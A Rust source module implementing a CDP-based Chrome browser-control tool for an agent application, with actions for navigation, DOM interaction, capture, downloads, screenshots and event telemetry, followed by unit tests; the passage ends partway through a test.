mod cdp;
mod download;
mod event_hub;
mod extract;
mod registry;
mod types;

pub use download::{capture_page_for_pin, capture_url_for_pin};
pub use registry::BrowserRegistry;
pub use types::{BrowserAction, BrowserArgs, CaptureMode, DialogAction, PasteSource, Tool};

use super::{
    AsyncTool, ToolContext, ToolMeta,
    executor::utils::http::{SsrfPolicy, validate_public_url},
};
use anyhow::{Context, Result, bail};
use reqwest::Url;
use serde_json::Value;
use std::{fmt::Write as _, path::PathBuf, time::Duration};
use tokio::time::sleep;

use cdp::{ElementTarget, human_delay, list_page_targets, resolve_page_target};
use download::{derive_filename, download_url_to_file};
use event_hub::DialogPolicy;
use extract::{extract_clean_article, extract_from_html, normalize_captured_text};
use types::{DEFAULT_EVENT_LIMIT, DEFAULT_IDLE_MS, DEFAULT_WAIT_SECS, MAX_EVENT_QUERY_LIMIT};

impl ToolMeta for Tool {
    const NAME: &'static str = "browser";
    const DESCRIPTION: &'static str = "Controls a visible persistent Chrome browser via CDP with a browser-level Event Hub that tracks real-time active tab focus, tab lifecycle, JavaScript console logs/exceptions, network activity, page load/idle stability, downloads, and JS dialogs across all open tabs. Supports launching/attaching (`open`), navigation, text/article/selection capture, DOM interaction (by CSS selector or `label`), hover, keyboard keys, waiting for elements or network idle (`wait_idle`), natural-language element location, DOM removal, JS evaluation, structured extraction, interactive element listing, instant pasting, binary file downloads, accessibility snapshots, screenshots, and live telemetry (`events`, `console`, `network`, `dialog`). Attaches to a running Chrome on browser.cdp_port (automatically following the active visible tab unless tab_id is specified), or spawns a detached persistent Chrome instance shared across Archon sessions. Use `close` to detach this session while leaving Chrome open, or `quit` to shut Chrome down via CDP.";
    const SUBACTIONS: &'static [&'static str] = &[
        "open",
        "goto",
        "read",
        "capture",
        "tabs",
        "click",
        "hover",
        "type",
        "paste",
        "key",
        "wait_for",
        "wait_idle",
        "eval",
        "extract",
        "find",
        "locate",
        "remove",
        "download",
        "screenshot",
        "snapshot",
        "events",
        "console",
        "network",
        "dialog",
        "status",
        "close",
        "quit",
    ];
    const DEFAULT_ACTION: Option<&'static str> = Some("open");
    const PARAM_HINT: &'static str = "<action> [url|selector|mode|key|description|category|dialog_action] [text|source|scope] [key=val]";
    const SHORT_SUMMARY: &'static str = "Control a visible persistent Chrome browser via CDP with a browser-level Event Hub (open, navigate, active-tab tracking, capture, tabs, read, click, hover, type, paste, key, wait_for, wait_idle, eval, extract, find, locate, remove, download, screenshot, snapshot, events, console, network, dialog, close/detach, quit).";
    type Args = BrowserArgs;

    fn positional_keys(
        token: &str,
        map: &serde_json::Map<String, serde_json::Value>,
    ) -> &'static [&'static str] {
        if !map.contains_key("action") && Self::SUBACTIONS.contains(&token) {
            &["action"]
        } else {
            match map
                .get("action")
                .and_then(serde_json::Value::as_str)
                .unwrap_or("")
            {
                "goto" => &["url", "selector"],
                "read" | "click" | "hover" | "wait_for" | "remove" => &["selector"],
                "capture" => &["mode", "selector"],
                "type" => &["selector", "text"],
                "paste" => &["selector", "text", "source"],
                "key" => &["key", "selector"],
                "find" => &["text", "scope"],
                "locate" => &["description", "scope"],
                "eval" => &["script"],
                "screenshot" => &["selector"],
                "download" => &["url", "path"],
                "events" | "console" | "network" => &["category", "text"],
                "dialog" => &["dialog_action", "text"],
                _ => &[],
            }
        }
    }

    fn header_label(args: &Value) -> Option<String> {
        let action = args.get("action").and_then(Value::as_str).unwrap_or("");
        if action.is_empty() {
            return None;
        }
        // Pick the most informative secondary parameter for this action.
        let detail: &str = match action {
            "goto" | "download" => args.get("url").and_then(Value::as_str).unwrap_or("").trim(),
            "click" | "hover" | "type" | "paste" | "read" | "wait_for" | "remove"
            | "screenshot" => {
                let sel = args
                    .get("selector")
                    .and_then(Value::as_str)
                    .unwrap_or("")
                    .trim();
                if !sel.is_empty() {
                    sel
                } else {
                    args.get("label")
                        .and_then(Value::as_str)
                        .unwrap_or("")
                        .trim()
                }
            }
            "key" => args.get("key").and_then(Value::as_str).unwrap_or("").trim(),
            "find" => args
                .get("text")
                .and_then(Value::as_str)
                .unwrap_or("")
                .trim(),
            "locate" => args
                .get("description")
                .and_then(Value::as_str)
                .unwrap_or("")
                .trim(),
            _ => "",
        };
        if detail.is_empty() {
            Some(action.to_string())
        } else {
            Some(format!("{action} {detail}"))
        }
    }

    fn format_result(_args: &Value, result: &str, _is_error: bool) -> String {
        result.to_string()
    }
}

impl AsyncTool for Tool {
    async fn execute(args: Self::Args, ctx: &ToolContext) -> Result<String> {
        let reg = BrowserRegistry::global();
        let wait_secs = args.wait_secs.unwrap_or(DEFAULT_WAIT_SECS).clamp(1, 60);
        let cdp_port = ctx.config.browser.cdp_port;
        let profile_dir = &ctx.config.browser.cdp_user_data_dir;
        let persistent = ctx.config.browser.persistent;
        let tab_sel = args.tab_id.as_deref();

        match args.action {
            BrowserAction::Open => {
                reg.get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                Ok(reg.status(cdp_port, tab_sel).await)
            }

            BrowserAction::Close => reg.close().await,

            BrowserAction::Quit => reg.quit(cdp_port).await,

            BrowserAction::Status => Ok(reg.status(cdp_port, tab_sel).await),

            BrowserAction::Tabs => {
                let pages = list_page_targets(cdp_port).await?;
                if pages.is_empty() {
                    return Ok("No open browser tabs found.".into());
                }
                let hub = reg.ensure_hub(cdp_port).await.ok();
                let active_id = match hub.as_ref() {
                    Some(h) => h
                        .resolve_active_target(&pages, None)
                        .await
                        .ok()
                        .map(|p| p.id.clone()),
                    None => reg
                        .session
                        .lock()
                        .await
                        .as_ref()
                        .map(|s| s.target_id.clone()),
                };
                let mut out = format!("Open browser tabs ({}):\n", pages.len());
                for (idx, p) in pages.iter().enumerate() {
                    let is_active = active_id.as_deref() == Some(p.id.as_str());
                    let marker = if is_active { "*" } else { " " };
                    let title = if p.title.trim().is_empty() {
                        "(untitled)"
                    } else {
                        p.title.trim()
                    };
                    let mut badges = Vec::new();
                    if is_active {
                        badges.push("active".to_string());
                    }
                    if let Some(ref h) = hub {
                        let b = h.target_badges(&p.id);
                        if b.focused {
                            badges.push("focused".to_string());
                        } else if b.visible && !is_active {
                            badges.push("visible".to_string());
                        }
                        if b.loading {
                            badges.push("loading".to_string());
                        }
                        if b.has_dialog {
                            badges.push("dialog".to_string());
                        }
                        if b.in_flight_requests > 0 {
                            badges.push(format!("{} req", b.in_flight_requests));
                        }
                        if b.console_errors > 0 {
                            badges.push(format!("{} err", b.console_errors));
                        }
                    }
                    let badge_str = if badges.is_empty() {
                        String::new()
                    } else {
                        format!(" [{}]", badges.join(", "))
                    };
                    let _ = writeln!(
                        out,
                        "{marker} [{idx}] {title}{badge_str}\n      URL: {}\n      ID:  {}",
                        p.url, p.id
                    );
                }
                Ok(out.trim_end().to_string())
            }

            BrowserAction::Capture => {
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                let mode = args.mode.unwrap_or(CaptureMode::Auto);
                let sel = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty());

                let (captured_kind, body) = if let Some(css) = sel {
                    let text = session
                        .read_selector_text(css, Duration::from_secs(wait_secs))
                        .await?;
                    (format!("selector ({css})"), normalize_captured_text(&text))
                } else {
                    match mode {
                        CaptureMode::Selection => {
                            let selected = session.read_selection().await?;
                            if selected.is_empty() {
                                bail!(
                                    "No text is currently highlighted in the active browser tab."
                                );
                            }
                            ("selection".to_string(), selected)
                        }
                        CaptureMode::Article => {
                            let html = session.get_outer_html().await?;
                            ("article".to_string(), extract_clean_article(&html))
                        }
                        CaptureMode::Full => {
                            let text = session.read_page_text().await?;
                            ("full".to_string(), text.trim().to_string())
                        }
                        CaptureMode::Auto => {
                            let selected = session.read_selection().await.unwrap_or_default();
                            if !selected.is_empty() {
                                ("selection".to_string(), selected)
                            } else {
                                let html = session.get_outer_html().await?;
                                ("article".to_string(), extract_clean_article(&html))
                            }
                        }
                    }
                };

                let display_title = if title.trim().is_empty() {
                    url.as_str()
                } else {
                    title.trim()
                };
                Ok(format!(
                    "[Web Clip: {display_title}]\nURL: {url}\nCaptured: {captured_kind}\n\n{body}"
                ))
            }

            BrowserAction::Goto => {
                let raw_url = args
                    .url
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'url' is required for browser:goto")?;

                let parsed =
                    Url::parse(raw_url).with_context(|| format!("Invalid URL: '{raw_url}'"))?;

                let policy = SsrfPolicy::from_config(
                    ctx.config.app.http_allow_private,
                    &ctx.config.app.http_allowed_cidrs,
                );
                validate_public_url(&parsed, &policy).await?;

                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                let hub = reg.current_hub(cdp_port).await;
                let baseline_seq = hub.as_ref().map(|h| h.latest_event_seq()).unwrap_or(0);
                session.goto(parsed.as_str()).await?;

                if let Some(sel) = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                {
                    session
                        .wait_for_selector(sel, Duration::from_secs(wait_secs))
                        .await?;
                }

                let final_url = session.current_url().await?;
                let title = session.title().await.unwrap_or_default();
                let mut out = format!("Navigated to: {final_url}\nTitle: {title}");
                if let Some(ref h) = hub {
                    let (new_events, _) = h.query_events(
                        Some(&session.target_id),
                        None,
                        None,
                        Some(baseline_seq),
                        50,
                    );
                    let js_errors = new_events
                        .iter()
                        .filter(|e| e.category == "exception" || e.event == "console_error")
                        .count();
                    let net_errors = new_events
                        .iter()
                        .filter(|e| e.event == "network_failed" || e.event == "network_http_error")
                        .count();
                    let has_dialog = h.has_pending_dialog(&session.target_id);
                    if js_errors > 0 || net_errors > 0 || has_dialog {
                        let mut notes = Vec::new();
                        if js_errors > 0 {
                            notes.push(format!("{js_errors} JS/console error(s)"));
                        }
                        if net_errors > 0 {
                            notes.push(format!("{net_errors} failed/4xx+ request(s)"));
                        }
                        if has_dialog {
                            notes.push("JS dialog open".to_string());
                        }
                        let _ = write!(
                            out,
                            "\nObserved during navigation: {} (inspect with browser:console / browser:network / browser:dialog)",
                            notes.join(", ")
                        );
                    }
                }
                Ok(out)
            }

            BrowserAction::Read => {
                sleep(human_delay(200, 600)).await;
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                let has_target = args
                    .selector
                    .as_deref()
                    .is_some_and(|s| !s.trim().is_empty())
                    || args.label.as_deref().is_some_and(|s| !s.trim().is_empty());
                let text = if has_target {
                    let target = ElementTarget::from_args(
                        args.selector.as_deref(),
                        args.label.as_deref(),
                        args.scope.as_deref(),
                        "read",
                    )?;
                    session
                        .read_target_text(target, Duration::from_secs(wait_secs))
                        .await?
                } else {
                    session.read_page_text().await?
                };
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                Ok(format!("URL: {url}\nTitle: {title}\n\n{}", text.trim()))
            }

            BrowserAction::Click => {
                sleep(human_delay(200, 600)).await;
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "click",
                )?;
                let desc = target.display();
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                session
                    .click_target(target, Duration::from_secs(wait_secs))
                    .await?;
                let url = session.current_url().await.unwrap_or_default();
                Ok(format!("Clicked {desc}. Current URL: {url}"))
            }

            BrowserAction::Hover => {
                sleep(human_delay(200, 600)).await;
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "hover",
                )?;
                let desc = target.display();
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                session
                    .hover_target(target, Duration::from_secs(wait_secs))
                    .await?;
                Ok(format!("Hovered over {desc}."))
            }

            BrowserAction::Type => {
                sleep(human_delay(200, 600)).await;
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "type",
                )?;
                let desc = target.display();
                let text = args
                    .text
                    .as_deref()
                    .context("'text' is required for browser:type")?;
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                session
                    .type_target(target, text, args.clear, Duration::from_secs(wait_secs))
                    .await?;
                Ok(format!("Typed {} chars into {desc}.", text.chars().count()))
            }

            BrowserAction::Paste => {
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "paste",
                )?;
                let desc = target.display();
                let (text, label) = match (args.text, args.source) {
                    (Some(t), Some(_)) => (
                        t,
                        " [note: 'source' was ignored because 'text' was provided]",
                    ),
                    (Some(t), None) => (t, ""),
                    (None, None | Some(PasteSource::Clipboard)) => {
                        let clip = tokio::task::spawn_blocking(
                            crate::attachments::read_text_from_clipboard,
                        )
                        .await
                        .map_err(|e| anyhow::anyhow!("Clipboard task panicked: {e}"))??;
                        (clip, " from clipboard")
                    }
                };
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                let contenteditable = session
                    .paste_target(target, &text, args.clear, Duration::from_secs(wait_secs))
                    .await?;
                if contenteditable {
                    Ok(format!(
                        "Pasted {} chars{label} into contenteditable {desc} (verify the editor accepted it).",
                        text.chars().count()
                    ))
                } else {
                    Ok(format!(
                        "Pasted {} chars{label} into {desc}.",
                        text.chars().count()
                    ))
                }
            }

            BrowserAction::Key => {
                let key = args
                    .key
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'key' is required for browser:key")?;
                let has_target = args
                    .selector
                    .as_deref()
                    .is_some_and(|s| !s.trim().is_empty())
                    || args.label.as_deref().is_some_and(|s| !s.trim().is_empty());
                let target = if has_target {
                    Some(ElementTarget::from_args(
                        args.selector.as_deref(),
                        args.label.as_deref(),
                        args.scope.as_deref(),
                        "key",
                    )?)
                } else {
                    None
                };
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                session
                    .press_key(key, target, Duration::from_secs(wait_secs))
                    .await?;
                match target {
                    Some(t) => Ok(format!("Pressed key '{key}' on {}.", t.display())),
                    None => Ok(format!("Pressed key '{key}'.")),
                }
            }

            BrowserAction::WaitFor => {
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "wait_for",
                )?;
                let desc = target.display();
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                session
                    .wait_for_target(target, Duration::from_secs(wait_secs))
                    .await?;
                Ok(format!("Element {desc} is present."))
            }

            BrowserAction::Eval => {
                let script = args
                    .script
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'script' is required for browser:eval")?;
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                let result = session.evaluate(script).await?;
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Extract => {
                sleep(human_delay(200, 600)).await;
                let selector = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'selector' is required for browser:extract")?;
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                let source = session.get_outer_html().await?;
                let result = extract_from_html(&source, selector)?;
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Find => {
                sleep(human_delay(200, 600)).await;
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                let elements = session
                    .list_interactive_elements(30, args.text.as_deref(), args.scope.as_deref())
                    .await?;
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                let result = serde_json::json!({
                    "url": url,
                    "title": title,
                    "count": elements.len(),
                    "elements": elements
                });
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Locate => {
                sleep(human_delay(200, 600)).await;
                let desc = args
                    .description
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'description' is required for browser:locate")?;
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                let candidates = session
                    .locate_elements(desc, args.scope.as_deref(), 8)
                    .await?;
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                let result = serde_json::json!({
                    "url": url,
                    "title": title,
                    "description": desc,
                    "count": candidates.len(),
                    "candidates": candidates
                });
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Remove => {
                let target = ElementTarget::from_args(
                    args.selector.as_deref(),
                    args.label.as_deref(),
                    args.scope.as_deref(),
                    "remove",
                )?;
                let ancestors = args.ancestors.unwrap_or(0);
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                session
                    .remove_target(target, ancestors, args.all, Duration::from_secs(wait_secs))
                    .await
            }

            BrowserAction::Download => {
                let raw_url = args
                    .url
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .context("'url' is required for browser:download")?;

                let parsed =
                    Url::parse(raw_url).with_context(|| format!("Invalid URL: '{raw_url}'"))?;

                // Resolve output path.
                let out_path: PathBuf = match args
                    .path
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                {
                    Some(rel) => ctx.resolve_new_path(rel)?,
                    None => {
                        let tmp_dir = crate::tools::comfyui::resolve_media_temp_dir();
                        std::fs::create_dir_all(&tmp_dir).with_context(|| {
                            format!("Cannot create media temp directory '{}'", tmp_dir.display())
                        })?;
                        tmp_dir.join(derive_filename(&parsed))
                    }
                };

                let (final_url, content_type, bytes) = download_url_to_file(
                    raw_url,
                    &out_path,
                    ctx.config.app.http_allow_private,
                    &ctx.config.app.http_allowed_cidrs,
                )
                .await?;

                let path_display = out_path.display().to_string();
                Ok(format!(
                    "Downloaded {path_display} ({} bytes, {content_type})\nSource: {final_url}",
                    bytes
                ))
            }

            BrowserAction::Screenshot => {
                sleep(human_delay(200, 600)).await;
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                let sel = args
                    .selector
                    .as_deref()
                    .map(str::trim)
                    .filter(|s| !s.is_empty());
                let png = session.screenshot(sel, args.full_page).await?;
                let byte_len = png.len();

                // Stage raw PNG bytes directly into the session's image registry
                // without a temp-file round-trip or re-encoding. The engine's
                // revision check automatically emits `AttachmentsUpdated`.
                if let Some(registry) = ctx.attachments.clone() {
                    let entry =
                        tokio::task::spawn_blocking(move || registry.stage_screenshot_bytes(&png))
                            .await
                            .map_err(|e| {
                                anyhow::anyhow!("Screenshot staging task panicked: {e}")
                            })??;
                    return Ok(format!(
                        "Captured screenshot i#{} ({}x{}, {byte_len} bytes) as a ref-only session image — inspect with `image_analyze(\"i#{}\")` or reference `i#{}` in image tools.\n  image: {}",
                        entry.id,
                        entry.dimensions.0,
                        entry.dimensions.1,
                        entry.id,
                        entry.id,
                        entry.path.display()
                    ));
                }

                // Headless / subagent fallback with no active session registry.
                let tmp_dir = crate::tools::comfyui::resolve_media_temp_dir();
                std::fs::create_dir_all(&tmp_dir).with_context(|| {
                    format!("Cannot create media temp directory '{}'", tmp_dir.display())
                })?;
                let out_path = tmp_dir.join(format!(
                    "archon-screenshot-{}.png",
                    chrono::Local::now().format("%Y%m%d_%H%M%S_%3f")
                ));
                std::fs::write(&out_path, &png).with_context(|| {
                    format!("Failed to write screenshot to {}", out_path.display())
                })?;

                Ok(format!(
                    "Saved screenshot ({byte_len} bytes) to {}\nNo active session to attach to (headless/subagent).",
                    out_path.display()
                ))
            }

            BrowserAction::Snapshot => {
                sleep(human_delay(200, 600)).await;
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                let tree = session.snapshot_ax_tree().await?;
                Ok(format!("URL: {url}\nTitle: {title}\n\n{}", tree.trim_end()))
            }

            BrowserAction::Events => {
                let hub = reg.ensure_hub(cdp_port).await?;
                if args.reset {
                    hub.reset_events();
                    return Ok("Cleared browser event log.".into());
                }
                let limit = args
                    .limit
                    .unwrap_or(DEFAULT_EVENT_LIMIT)
                    .clamp(1, MAX_EVENT_QUERY_LIMIT);
                let target_filter = if args.all {
                    None
                } else if let Some(sel) = tab_sel.filter(|s| !s.trim().is_empty()) {
                    let pages = list_page_targets(cdp_port).await?;
                    Some(resolve_page_target(&pages, Some(sel))?.id.clone())
                } else {
                    let pages = list_page_targets(cdp_port).await?;
                    if pages.is_empty() {
                        None
                    } else {
                        Some(hub.resolve_active_target(&pages, tab_sel).await?.id.clone())
                    }
                };
                let (events, latest_seq) = hub.query_events(
                    target_filter.as_deref(),
                    args.category.as_deref(),
                    args.text.as_deref(),
                    args.since,
                    limit,
                );
                let result = serde_json::json!({
                    "latest_seq": latest_seq,
                    "count": events.len(),
                    "events": events,
                });
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Console => {
                let hub = reg.ensure_hub(cdp_port).await?;
                if args.reset {
                    hub.reset_console();
                    return Ok("Cleared captured browser console log.".into());
                }
                let limit = args
                    .limit
                    .unwrap_or(DEFAULT_EVENT_LIMIT)
                    .clamp(1, MAX_EVENT_QUERY_LIMIT);
                let target_filter = if args.all {
                    None
                } else {
                    let pages = list_page_targets(cdp_port).await?;
                    if pages.is_empty() {
                        None
                    } else {
                        Some(hub.resolve_active_target(&pages, tab_sel).await?.id.clone())
                    }
                };
                let entries = hub.query_console(
                    target_filter.as_deref(),
                    args.category.as_deref(),
                    args.text.as_deref(),
                    limit,
                );
                let result = serde_json::json!({
                    "target_id": target_filter,
                    "count": entries.len(),
                    "entries": entries,
                });
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Network => {
                let hub = reg.ensure_hub(cdp_port).await?;
                if args.reset {
                    hub.reset_network();
                    return Ok("Cleared captured browser network log.".into());
                }
                let limit = args
                    .limit
                    .unwrap_or(DEFAULT_EVENT_LIMIT)
                    .clamp(1, MAX_EVENT_QUERY_LIMIT);
                let target_filter = if args.all {
                    None
                } else {
                    let pages = list_page_targets(cdp_port).await?;
                    if pages.is_empty() {
                        None
                    } else {
                        Some(hub.resolve_active_target(&pages, tab_sel).await?.id.clone())
                    }
                };
                let (requests, in_flight_count) = hub.query_network(
                    target_filter.as_deref(),
                    args.category.as_deref(),
                    args.text.as_deref(),
                    limit,
                );
                let result = serde_json::json!({
                    "target_id": target_filter,
                    "in_flight_count": in_flight_count,
                    "count": requests.len(),
                    "requests": requests,
                });
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::WaitIdle => {
                let session = reg
                    .get_or_init(cdp_port, profile_dir, persistent, tab_sel)
                    .await?;
                let hub = reg.ensure_hub(cdp_port).await?;
                let idle_ms = args.idle_ms.unwrap_or(DEFAULT_IDLE_MS).clamp(50, 10_000);
                let report = hub
                    .wait_for_idle(
                        &session.target_id,
                        Duration::from_millis(idle_ms),
                        Duration::from_secs(wait_secs),
                    )
                    .await;
                let url = session.current_url().await.unwrap_or_default();
                let title = session.title().await.unwrap_or_default();
                let result = serde_json::json!({
                    "url": url,
                    "title": title,
                    "report": report,
                });
                Ok(serde_json::to_string_pretty(&result)?)
            }

            BrowserAction::Dialog => {
                let hub = reg.ensure_hub(cdp_port).await?;
                let target_filter = if let Some(sel) = tab_sel.filter(|s| !s.trim().is_empty()) {
                    let pages = list_page_targets(cdp_port).await?;
                    Some(resolve_page_target(&pages, Some(sel))?.id.clone())
                } else {
                    None
                };
                let action = args.dialog_action.unwrap_or(DialogAction::Status);
                match action {
                    DialogAction::Status => {
                        let result = serde_json::json!({
                            "policy": hub.dialog_policy(),
                            "pending_dialogs": hub.pending_dialogs(),
                        });
                        Ok(serde_json::to_string_pretty(&result)?)
                    }
                    DialogAction::Accept => {
                        hub.handle_dialog(target_filter.as_deref(), true, args.text.as_deref())
                            .await
                    }
                    DialogAction::Dismiss => {
                        hub.handle_dialog(target_filter.as_deref(), false, None)
                            .await
                    }
                    DialogAction::AutoAccept => {
                        hub.set_dialog_policy(DialogPolicy::AutoAccept);
                        let mut msg = "Dialog policy set to auto_accept.".to_string();
                        if !hub.pending_dialogs().is_empty()
                            && let Ok(handled) = hub
                                .handle_dialog(target_filter.as_deref(), true, args.text.as_deref())
                                .await
                        {
                            let _ = write!(msg, "\n{handled}");
                        }
                        Ok(msg)
                    }
                    DialogAction::AutoDismiss => {
                        hub.set_dialog_policy(DialogPolicy::AutoDismiss);
                        let mut msg = "Dialog policy set to auto_dismiss.".to_string();
                        if !hub.pending_dialogs().is_empty()
                            && let Ok(handled) = hub
                                .handle_dialog(target_filter.as_deref(), false, None)
                                .await
                        {
                            let _ = write!(msg, "\n{handled}");
                        }
                        Ok(msg)
                    }
                    DialogAction::Manual => {
                        hub.set_dialog_policy(DialogPolicy::Manual);
                        Ok("Dialog policy set to manual.".into())
                    }
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used, clippy::expect_used)]
    use super::cdp::{
        CdpSession, PageTarget, find_chrome_binary, format_selector_error, has_return_statement,
        jitter_px, js_str, key_event_spec, random_window_size,
    };
    use super::download::is_binary_content_type;
    use super::event_hub::{
        BrowserEventHub, HubSideEffect, HubState, is_idle_blocking_request, pick_active_target_id,
    };
    use super::extract::format_ax_tree;
    use super::types::MAX_AX_TREE_LINES;
    use super::*;
    use tokio::time::Instant;

    #[test]
    fn has_return_statement_negative_cases() {
        assert!(!has_return_statement(
            "document.querySelector('.return-btn')"
        ));
        assert!(!has_return_statement("let returnCount = 0;"));
        assert!(!has_return_statement("el.setAttribute('data-return', '1')"));
    }

    #[test]
    fn has_return_statement_positive_cases() {
        assert!(has_return_statement("return 42;"));
        assert!(has_return_statement("return 42"));
        assert!(has_return_statement("let x = 1; return x;"));
        assert!(has_return_statement("{ return 'a'; }"));
        assert!(has_return_statement("if (x) return y; else return z;"));
    }

    #[test]
    fn has_return_statement_ignores_callback_return() {
        assert!(!has_return_statement(
            "[1,2,3].map(function (x) { return x; }).length"
        ));
        assert!(!has_return_statement(
            "[1,2,3].forEach(function (x) { return; })"
        ));
        assert!(!has_return_statement(
            "JSON.stringify({ fn: function () { return 1; } })"
        ));
    }

    #[test]
    fn has_return_statement_ignores_string_and_comment_return() {
        assert!(!has_return_statement("JSON.stringify({ s: 'return 1' })"));
        assert!(!has_return_statement("// return 1\ndocument.title"));
        assert!(!has_return_statement("/* return 1 */\ndocument.title"));
    }

    #[test]
    fn has_return_statement_allows_top_level_return_after_block() {
        // The second `return` is top-level (depth 0); the first is inside the
        // block and is correctly ignored.
        assert!(has_return_statement("if (x) { return 1; } return 2;"));
    }

    #[test]
    fn extract_from_html_pulls_text_and_attrs() {
        let html =
            r#"<html><body><article class="post" id="a1"><h2>Title A</h2></article></body></html>"#;
        let out = extract_from_html(html, "article.post h2").unwrap();
        let items = out["items"].as_array().expect("items array");
        assert_eq!(items.len(), 1);
        assert_eq!(items[0]["text"], "Title A");
        assert_eq!(out["count"], 1);
        assert_eq!(out["truncated"], false);
    }

    #[test]
    fn extract_from_html_follows_descendant_anchor_href() {
        let html = r#"<ul><li data-id="7"><a href="/doc/7">Read</a></li></ul>"#;
        let out = extract_from_html(html, "li").unwrap();
        let item = &out["items"][0];
        assert_eq!(item["attrs"]["data-id"], "7");
        assert_eq!(item["href"], "/doc/7");
        assert_eq!(item["text"], "Read");
    }

    #[test]
    fn extract_from_html_prefers_own_href() {
        let html = r#"<a class="link" href="/self">link <a href="/child">nested</a></a>"#;
        let out = extract_from_html(html, "a.link").unwrap();
        assert_eq!(out["items"][0]["href"], "/self");
    }

    #[test]
    fn extract_from_html_invalid_selector_errors() {
        // A leading combinator (no left-hand compound) is invalid CSS.
        assert!(extract_from_html("<html></html>", "> div").is_err());
    }

    #[test]
    fn extract_from_html_truncates_over_max() {
        let html = format!(
            "<ul>{}</ul>",
            std::iter::repeat_n("<li>x</li>", 220).collect::<String>()
        );
        let out = extract_from_html(&html, "li").unwrap();
        assert_eq!(out["count"], 200);
        assert_eq!(out["truncated"], true);
    }

    #[test]
    fn browser_args_deserialization() {
        let json = r#"{"action":"goto","url":"https://example.com","wait_secs":5}"#;
        let args: BrowserArgs = serde_json::from_str(json).unwrap();
        assert!(matches!(args.action, BrowserAction::Goto));
        assert_eq!(args.url.as_deref(), Some("https://example.com"));
        assert_eq!(args.wait_secs, Some(5));
    }

    #[test]
    fn browser_args_defaults() {
        let json = r#"{"action":"status"}"#;
        let args: BrowserArgs = serde_json::from_str(json).unwrap();
        assert!(matches!(args.action, BrowserAction::Status));
        assert_eq!(args.url, None);
        assert!(args.clear, "clear should default to true");
    }

    #[test]
    fn browser_args_find_action() {
        let args: BrowserArgs = serde_json::from_str(r#"{"action":"find"}"#).unwrap();
        assert!(matches!(args.action, BrowserAction::Find));
    }

    #[test]
    fn browser_args_screenshot_path_extraction() {
        let args: BrowserArgs = serde_json::from_str(r#"{"action":"screenshot"}"#).unwrap();
        assert!(matches!(args.action, BrowserAction::Screenshot));

        // `attach` is no longer a parameter — screenshots are always staged as an
        // attachment. Legacy payloads that still send it must deserialize cleanly.
        let legacy: BrowserArgs =
            serde_json::from_str(r#"{"action":"screenshot","attach":true}"#).unwrap();
        assert!(matches!(legacy.action, BrowserAction::Screenshot));

        // Direct in-memory staging via `SessionImageRegistry::stage_screenshot_bytes`
        // preserves raw PNG bytes verbatim and evicts prior screenshots.
        let mut png = Vec::new();
        image::ImageBuffer::from_fn(2, 2, |_, _| image::Rgba([0u8, 128, 255, 255]))
